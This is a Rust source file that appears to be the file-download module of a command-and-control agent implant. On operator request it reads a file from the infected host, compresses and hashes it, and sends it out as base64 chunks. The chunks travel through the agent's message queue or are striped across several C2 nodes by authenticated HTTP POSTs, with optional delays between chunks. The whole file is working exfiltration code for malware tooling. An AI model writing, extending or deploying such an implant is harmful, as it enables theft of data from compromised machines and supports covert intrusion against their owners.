


use std::sync::Arc;

use c2_download::DownloadParams;
use c2_protocol::b64_encode;
use serde_json::{json, Value};

use crate::Runtime;

fn fail(rt: &Runtime, id: u64, error: &str) {
    rt.outbox
        .enqueue(json!({ "type": "dl-error", "id": id, "error": error }).to_string());
}

pub(crate) async fn handle(rt: Arc<Runtime>, request: Value) {
    let Some(id) = request.get("id").and_then(Value::as_u64) else {
        return;
    };
    let Some(path) = request
        .get("path")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        fail(&rt, id, "path-required");
        return;
    };
    let mut params = DownloadParams::from_value(&request);
    params.chunk_size = params
        .chunk_size
        .min(rt.download_cap.load(std::sync::atomic::Ordering::SeqCst))
        .max(16);

    let prepared = tokio::task::spawn_blocking(move || {
        c2_download::prepare(std::path::Path::new(&path), &params)
    })
    .await;
    let prepared = match prepared {
        Ok(Ok(value)) => value,
        Ok(Err(error)) => {
            fail(&rt, id, &format!("read: {error}"));
            return;
        }
        Err(error) => {
            fail(&rt, id, &format!("prepare: {error}"));
            return;
        }
    };

    let chunks = prepared.compressed.len().div_ceil(params.chunk_size);
    
    
    let hashes: Vec<String> = prepared
        .compressed
        .chunks(params.chunk_size)
        .map(c2_download::blake3_hex)
        .collect();
    let begin = json!({
        "type": "dl-begin",
        "id": id,
        "name": prepared.name,
        "size": prepared.original_size,
        "compressed": prepared.compressed.len(),
        "sha256": prepared.sha256,
        "blake3": prepared.blake3,
        "hashes": hashes,
        "chunks": chunks,
    });
    rt.outbox.enqueue(begin.to_string());

    
    
    
    let plans: Vec<crate::NodePlan> = rt
        .node_plans
        .lock()
        .map(|plans| plans.iter().filter(|plan| plan.usable()).cloned().collect())
        .unwrap_or_default();
    let head = rt
        .current_node
        .lock()
        .map(|node| node.clone())
        .unwrap_or_default();
    if plans.len() > 1 {
        spread(rt.clone(), id, &prepared, &params, &plans, &head, &begin).await;
        return;
    }

    let delay = params.chunk_delay(chunks);
    for (seq, chunk) in prepared.compressed.chunks(params.chunk_size).enumerate() {
        
        
        if seq > 0 && !delay.is_zero() {
            tokio::time::sleep(delay).await;
        }
        let frame = json!({
            "type": "dl-chunk",
            "id": id,
            "seq": seq,
            "data": b64_encode(chunk),
        });
        rt.outbox.enqueue(frame.to_string());
    }
    rt.outbox
        .enqueue(json!({ "type": "dl-end", "id": id }).to_string());
}



async fn spread(
    rt: Arc<Runtime>,
    id: u64,
    prepared: &c2_download::Prepared,
    params: &c2_download::DownloadParams,
    plans: &[crate::NodePlan],
    head: &str,
    begin: &Value,
) {
    let data = Arc::new(prepared.compressed.clone());
    let chunk_size = params.chunk_size;
    let chunks = data.len().div_ceil(chunk_size);
    let delay = params.chunk_delay(chunks);
    let count = plans.len();
    let client = reqwest::Client::new();
    let mut workers = Vec::with_capacity(count);
    for (index, plan) in plans.iter().cloned().enumerate() {
        let client = client.clone();
        let data = data.clone();
        let agent = rt.agent_id.clone();
        let head = head.to_string();
        let begin = begin.clone();
        tracing::debug!(node = %plan.node, chunks, "download stripe");
        workers.push(tokio::spawn(async move {
            let _ = post(&client, &plan, &agent, &begin).await;
            let mut first = true;
            for seq in (0..chunks).filter(|seq| seq % count == index) {
                if !first && !delay.is_zero() {
                    tokio::time::sleep(delay).await;
                }
                first = false;
                let start = seq * chunk_size;
                let end = (start + chunk_size).min(data.len());
                let frame = json!({
                    "type": "dl-chunk",
                    "id": id,
                    "seq": seq,
                    "data": b64_encode(&data[start..end]),
                    "head": head,
                    "agent": agent,
                });
                let _ = post(&client, &plan, &agent, &frame).await;
            }
            let end = json!({ "type": "dl-end", "id": id, "head": head, "agent": agent });
            let _ = post(&client, &plan, &agent, &end).await;
        }));
    }
    for worker in workers {
        let _ = worker.await;
    }
}

async fn post(client: &reqwest::Client, plan: &crate::NodePlan, agent: &str, frame: &Value) -> bool {
    let kind = frame.get("type").and_then(Value::as_str).unwrap_or("");
    
    
    for attempt in 0..3 {
        match client
            .post(format!("{}/result", plan.http_url))
            .bearer_auth(&plan.token)
            .header("X-C2-Agent", agent)
            .json(frame)
            .send()
            .await
        {
            Ok(response) if response.status().is_success() => return true,
            Ok(response) => {
                tracing::debug!(node = %plan.node, kind, status = %response.status(), "download post rejected");
                return false;
            }
            Err(error) => {
                tracing::debug!(node = %plan.node, kind, attempt, error = %error, "download post failed");
                tokio::time::sleep(std::time::Duration::from_millis(50 * (attempt + 1))).await;
            }
        }
    }
    false
}
